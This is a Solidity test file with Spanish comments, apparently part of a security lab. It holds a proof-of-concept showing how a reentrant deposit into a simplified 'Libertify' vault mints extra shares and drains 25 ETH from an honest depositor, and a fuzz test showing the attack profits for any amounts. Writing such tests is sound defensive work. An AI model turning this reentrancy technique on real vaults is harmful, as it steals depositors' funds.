// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {IVault} from "./utils/IVault.sol";
import {VaultTest} from "./utils/VaultTest.sol";
import {LibertifyVault} from "../src/LibertifyVault.sol";
import {Router} from "./mocks/Router.sol";
import {MaliciousExecutor} from "./attackers/MaliciousExecutor.sol";

/// El vault vulnerable: el PoC.
contract LibertifyVaultTest is VaultTest {
    function deployVault(Router _router) internal override returns (IVault) {
        return IVault(address(new LibertifyVault(_router)));
    }

    // ---------------------------------------------------------------------------------------
    // PoC: el ataque de Libertify, simplificado
    // ---------------------------------------------------------------------------------------

    /// Alice deposita 100. El atacante hace un depósito de 100 que, durante el swap y antes de
    /// devolver su resultado, dispara otro de 100. El de afuera divide la `totalSupply` nueva
    /// (200) por la foto vieja de `nav` (100) y recibe 200 shares en lugar de 100.
    function test_Exploit_ReentrancyMintsExtraShares() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honest));

        MaliciousExecutor attacker = new MaliciousExecutor{value: 200 ether}(vault);
        attacker.attack(100 ether, 100 ether);

        // El atacante puso 200 y se llevó 225: los 25 de más son de Alice.
        assertEq(address(attacker).balance, 225 ether, "el atacante gana 25 ETH");

        // A Alice le quedan 100 shares de las 100 que hay, pero el vault tiene solo 75 ETH.
        vm.prank(alice);
        uint256 recovered = vault.exit();
        assertEq(recovered, 75 ether, "Alice pierde 25 ETH");
        assertEq(address(vault).balance, 0);
    }

    /// Lo mismo con montos al azar: no es que 100/100 sea un caso afortunado. Con cualquier
    /// depósito de afuera y de adentro, el atacante se lleva más de lo que puso, y lo que gana
    /// lo pierde Alice. (Las cotas evitan montos de unos pocos wei, donde el redondeo de la
    /// división se come la ganancia.)
    function testFuzz_Exploit_AlwaysProfits(uint256 outerAmount, uint256 innerAmount) public {
        outerAmount = bound(outerAmount, 0.01 ether, 1_000 ether);
        innerAmount = bound(innerAmount, 0.01 ether, 1_000 ether);

        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honest));

        MaliciousExecutor attacker = new MaliciousExecutor{value: outerAmount + innerAmount}(vault);
        attacker.attack(outerAmount, innerAmount);

        assertGt(address(attacker).balance, outerAmount + innerAmount, "el atacante gana");
        vm.prank(alice);
        assertLt(vault.exit(), 100 ether, "Alice pierde");
    }
}
